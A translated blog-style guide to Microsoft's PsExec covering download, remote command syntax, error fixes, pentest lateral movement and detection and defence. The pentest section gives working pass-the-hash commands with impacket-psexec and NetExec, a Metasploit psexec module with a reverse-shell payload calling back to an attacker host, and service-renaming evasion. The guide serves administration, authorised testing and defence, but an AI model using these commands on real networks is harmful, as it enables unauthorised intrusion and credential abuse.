---
title: "PsExec: Download, Commands, Errors and Use in Pentesting"
description: "PsExec explained: official download, remote commands, PowerShell, SYSTEM and Access denied errors. Then pass the hash with Impacket, log traces and defenses."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**PsExec is the Microsoft tool that runs a command on another Windows computer over the network.** Here you'll find the official download, ready-to-use commands, and fixes for the most common errors. Then the offensive side: how it's used for lateral movement, even from Kali and with just the hash, what traces it leaves, and how to stop it.

## What is PsExec and what is it used for?

PsExec is part of **PsTools**, the free collection of Sysinternals tools from Microsoft. You give it a computer name and a command, and it runs the command there and sends back the result. You don't need to install anything on that computer first.

An administrator uses it to run a check across many machines or fix a PC that's far away. Attackers use it for the same reason: with a valid password, they hop from one computer to the next. MITRE catalogs it as S0029 and links it to groups such as Volt Typhoon, Turla and Akira.

## PsExec download and installation

Download only from the [official Microsoft page](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). A `psexec.exe` taken from somewhere else may have been tampered with. From PowerShell:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Checks the Microsoft signature
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

There's no installer: copy it into a folder on your `PATH` and run it. The archive contains `PsExec.exe` and `PsExec64.exe`, the one for 64-bit systems. The first time, accept the license, or a script will hang waiting for the window:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

It works from Windows 8.1 and Windows Server 2012 onward. If your antivirus flags it as “remote admin,” that doesn't mean it's infected: Microsoft says the tools are clean, but malware has abused them.

## How PsExec works

PsExec uses pieces Windows already has: file sharing (**SMB**, port 445) and services, the programs that run in the background.

![What PsExec does when you run a command](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtZb3VyIFBDIHwgUmVtb3RlIGNvbXB1dGVyJnF1b3Q7LCAmcXVvdDshIDEgJmd0OyAyIHwgQ29ubmVjdHMgdG8gdGhlIGFkbWluaXN0cmF0aXZlIHNoYXJlJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IENvcGllcyB0aGUgUFNFWEVTVkMuZXhlIGZpbGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ3JlYXRlcyBhbmQgc3RhcnRzIHRoZSBQU0VYRVNWQyBzZXJ2aWNlJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFNlbmRzIHRoZSBjb21tYW5kIHJlc3VsdCBiYWNrJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQxNiIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9Ijg4LjMwNDIiIHk9Ijg5IiB3aWR0aD0iMzgzLjM5MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gQ29ubmVjdHMgdG8gdGhlIGFkbWluaXN0cmF0aXZlIHNoYXJlPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjExNC40OTgiIHk9IjE2MiIgd2lkdGg9IjMzMS4wMDQiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIENvcGllcyB0aGUgUFNFWEVTVkMuZXhlIGZpbGU8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjIxMSIgeDI9IjQxMCIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iOTUuODE1NiIgeT0iMjM1IiB3aWR0aD0iMzY4LjM2OSIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gQ3JlYXRlcyBhbmQgc3RhcnRzIHRoZSBQU0VYRVNWQzwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjI4MCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+c2VydmljZTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMzA3IiB4Mj0iNDEwIiB5Mj0iMzA3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMTAuNjQ2IiB5PSIzMzEiIHdpZHRoPSIzMzguNzA4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzUzIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBTZW5kcyB0aGUgY29tbWFuZCByZXN1bHQgYmFjazwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMzgwIiB4Mj0iMTUwIiB5Mj0iMzgwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+WW91ciBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlJlbW90ZSBjb21wdXRlcjwvdGV4dD4KPC9zdmc+Cg==)

The result comes back through a **named pipe**, a channel with a name that two programs use to talk to each other. At the end, the service is removed. There's no switch to enable PsExec: the remote computer needs three things.

- **Port 445 open** toward the remote computer.
- **An administrator account** on that computer. Being a Domain Admin isn't required.
- **The `ADMIN$` share** reachable and writable: it's the `C:\Windows` folder as seen from the network, which Windows creates on its own.

To check all of them together, try connecting to the share. The asterisk makes it ask for the password, so the password isn't left behind in the command:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

For protocol details, see the guide to SMB and port 445.

## PsExec commands: syntax, switches and examples

The computer comes first, then the options, and the command to run last:

```cmd
psexec \\computer [options] command [arguments]
```

| Option | What it does |
| --- | --- |
| `-u` and `-p` | User and password. Without `-p`, you're prompted for the password, and it isn't shown |
| `-s` | Runs as SYSTEM, the most powerful account on the machine |
| `-h` | Uses full administrator rights, if the account has them |
| `-i` | Shows the program on the desktop of the given session |
| `-c` | Copies your program to the remote computer first |
| `-d` | Doesn't wait for the program to finish |
| `-l` | Runs with the rights of a limited user |
| `-w` | Working folder on the remote computer |
| `-n` | Seconds to wait for the connection |
| `-r` | Changes the service name |
| `-accepteula`, `-nobanner` | No license window, no banner |

Avoid `-p` when you can. On the network the password travels encrypted, but on your PC it stays in the command line, which Windows logs may save.

### Open a remote cmd prompt

It's the most common use: a `cmd` window working on the other computer.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Type `hostname` to check which machine you're on, and `exit` to leave. If one command is enough, put it at the end:

```cmd
:: Network configuration
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Who is connected
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: With a pipe you need cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Without `-u`, the command runs under your account, but from there it can't reach other network resources. If it needs to read a shared folder, specify the user with `-u`.

### PsExec: run as SYSTEM or as administrator

With `-s`, the command runs as **SYSTEM**. It's needed for things that even an administrator can't touch, such as the SAM and SECURITY registry keys. It also works on your own PC, if you don't name a computer:

```cmd
:: Prompt as SYSTEM on the remote computer
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Registry as SYSTEM on your PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

For your account's full rights without becoming SYSTEM, use `-h`. For the second example, open the prompt with “Run as administrator.”

### PsExec with PowerShell

PowerShell is just another program: put it in place of `cmd.exe`. For a script, copy it to the remote computer first and give the full path, because `-c` only copies executable programs:

```cmd
:: Just one command
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: A script
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Running programs, batch files and MSI packages

```cmd
:: Copies a program from your PC and runs it
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: A batch file already there
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: An MSI package, with no windows and no restart
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

The paths after the command are always the ones on the remote computer.

### Multiple computers at once

Write one name per line in a text file and pass it with the at sign:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

With `\\*`, the command runs on every computer in the domain. Try it on just one first: a mistake there becomes a mistake everywhere.

### Starting services and rebooting a PC remotely

These are the jobs an admin most often uses PsExec for, usually when other ways in are still off:

```cmd
:: Enables PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Enables Remote Desktop
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Updates group policy
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Restarts in one minute: PsExec isn't needed here
shutdown /r /m \\192.168.10.50 /t 60
```

For Remote Desktop, its firewall rule has to be enabled too. Attackers use the same commands to open a second route: if you find them in the logs, ask who ran them.

## PsExec access denied and other errors

**Access is denied** has three common causes:

1. **The account isn't an administrator** on that computer. Check it with `net use`, as above.
2. **It's a local account, and Windows strips its rights over the network.** This is a UAC protection: it applies to local accounts, not domain ones. The clean fix is a domain account that's an administrator on that PC.
3. **Your antivirus is blocking** the file copy or the service creation. Check its alerts on the remote computer.

To see whether UAC's protection is on, run this on the remote computer:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

If the value doesn't exist or is 0, the protection is on. With 1, it's off: fine in a lab, not in a company, because it reopens the door to stolen local accounts.

| Message | What to check |
| --- | --- |
| PsExec is not recognized as a command | The prompt can't find the file: go to the folder where you extracted it, or copy it to `C:\Windows\System32` |
| `The network path was not found` | Computer off, wrong name, or port 445 closed. Try the IP address |
| `Couldn't install PSEXESVC service` | Permissions, antivirus, or the `ADMIN$` share disabled |
| `The specified service already exists` | The old service is still there: remove it with `sc delete PSEXESVC` |
| `The handle is invalid` | Retry with `-h` or with `-i` |

## PsExec in pentests: lateral movement

Lateral movement means moving from one compromised computer to the others. With an administrator's password or hash, PsExec gives you a SYSTEM shell in seconds. The commands below are for labs, CTFs and tests authorized in writing.

Credentials usually come from a credential dump, from Kerberoasting, or from a reused password. Before you run it everywhere, ask BloodHound which machine gets you closer to the target: every attempt leaves traces.

### impacket-psexec from Kali

On Linux you use `psexec.py` from Impacket, which on Kali is called `impacket-psexec`. It does the same thing with a different service, and instead of a password it also accepts the hash or a ticket:

```bash
# You'll be prompted for the password
impacket-psexec CORP/administrator@192.168.10.50

# With the NT hash (pass the hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# With a Kerberos ticket you already have
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Just one command, without opening a shell
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

Pass the hash works because Windows, with NTLM authentication, uses the hash rather than the password. With Kerberos, it uses the computer name, never the IP. From the shell, `lget` downloads a file and `lput` uploads one. If accented letters come out wrong, add `-codec ibm850`.

### Finding where the credentials work

NetExec tries an account across the whole network. Where `Pwn3d!` shows up, you're an administrator, so PsExec will work:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Runs a command
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Know the account lockout policy first. A wrong hash tried several times can lock out a real user.

### PsExec with Metasploit

The Metasploit module does the same job and leaves you a Meterpreter session. In `SMBPass` you can put the password or the pair of hashes:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

It uploads a program to the target, which makes it easier for an antivirus to stop it.

### Doing the same without PsExec

PsExec automates something Windows can already do with `sc.exe`. If you can't bring tools, create the service yourself:

```cmd
:: Creates the service, starts it and reads the result
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Cleans up
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

The start command fails with a timeout error, because `cmd.exe` isn't a real service. The command has still run, though. If instead the machine has Internet access, PsExec can be run without downloading it:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Renaming the service: what stays visible

In a test agreed on in advance, you can check whether defenders only look for the name `PSEXESVC`:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

The name changes, the rest doesn't. Windows still registers a new service. In the Impacket 0.13.1 code, the pipe names stay the same too: the main one is called `RemCom_communicaton`, with a typo no normal program would have.

## Alternatives to PsExec

| Tool | Port | Copies a file | Creates a service | When to choose it |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Yes | Yes | You're on Windows and need SYSTEM right away |
| impacket-psexec | 445 | Yes | Yes | You're on Linux, or you only have the hash |
| smbexec | 445 | No | Yes, on every command | The uploaded program gets blocked |
| wmiexec | 135 and 445 | No | No | You want to avoid the service |
| dcomexec | 135 and 445 | No | No | WMI is blocked |
| Evil-WinRM | 5985 | No | No | WinRM is on and you want PowerShell |

For daily administration of your computers, the best choice is PowerShell Remoting: no files copied and no services created. PsExec is still handy when WinRM is off or you need SYSTEM.

## PSEXESVC.exe: detecting PsExec in logs

`PSEXESVC.exe` is the part of PsExec that runs on the remote computer, in `C:\Windows`. If you find it and no administrator uses PsExec, treat it as an intrusion until you have an explanation.

| Event | Log | What it tells you |
| --- | --- | --- |
| 7045 | System | A service was installed: name, file and account |
| 4697 | Security | The same thing, if the “Security System Extension” audit is on |
| 4624 type 3 | Security | Network logon: who and from where |
| 4672 | Security | The logon had administrator privileges |
| 5145 | Security | File opened or written in `ADMIN$` |
| Sysmon 11 | Sysmon | File created in `C:\Windows` |
| Sysmon 17 and 18 | Sysmon | Pipe created or used |

Start with 7045, which needs no configuration. Look for all new services, not just the ones with the famous name:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Then combine the signals: a type 3 logon, a new file in `C:\Windows`, and a new service in the same minute are PsExec or something similar, whatever its name. What type 3 means is explained in the guide to logon types.

### Traces that are often missed

We opened the official program to see what it writes, without running it. Besides the service, it uses a key file:

- **`PSEXEC-<HOST>-<8 digits>.key`** in `C:\Windows`. The name always follows this pattern, so it's a good clue even if the service has a different name.
- **`\pipe\PSEXESVC`**, the PsExec pipe. For Impacket, look for `RemCom_`.
- **`EulaAccepted`** in the registry of the computer the attack started from: it shows someone used PsExec there.

```powershell
# On the compromised computer
Get-ChildItem C:\Windows\PSEXEC-*.key

# On the source computer, as the suspect user
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Removing a leftover service

If the connection drops, the service can stay behind. If you suspect an attack, save files and logs first, then:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## How to defend against PsExec

PsExec doesn't exploit a flaw: it uses valid credentials. Removing the program helps little; what matters is making stolen passwords useless. In order of importance:

1. **Different passwords for each local administrator**, with [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), which changes them automatically. That way a stolen hash is good for one PC only.
2. **Port 445 closed between user PCs.** Two workstations almost never need to talk to each other, and the Windows firewall is enough.
3. **`LocalAccountTokenFilterPolicy` set to 0** or missing, as Windows ships by default.
4. **The Defender rule** that blocks processes created by PsExec and WMI. Turn it on in audit-only mode first.
5. **Domain admins only on servers that need them**, never on regular PCs.

The Defender rule is turned on like this, from PowerShell as administrator:

```powershell
# First, record only, to see what it would block
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

When you no longer see legitimate uses, switch from `AuditMode` to `Enabled`. Don't use it if you manage PCs with Microsoft Configuration Manager: its client depends on WMI.

## Frequently asked questions about PsExec

### Is PsExec a virus or is it safe?

It's a signed Microsoft tool, so it's safe if you download it from the official site. Antivirus programs flag it because many attackers use it.

### How do I use PsExec as a different user?

With `-u DOMAIN\user`. You'll be prompted for the password. For full administrator rights, add `-h`.

### Does PsExec work with a hash instead of a password?

The Sysinternals version has no option for the hash. `impacket-psexec` does, using `-hashes`.

### Is PsExec included in Windows 11?

No, you have to download it separately. Then you use it the same way as in earlier versions.

### Does PsExec leave traces?

Yes: at least event 7045 and the network logon. Renaming the service doesn't remove them.

## Sources

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
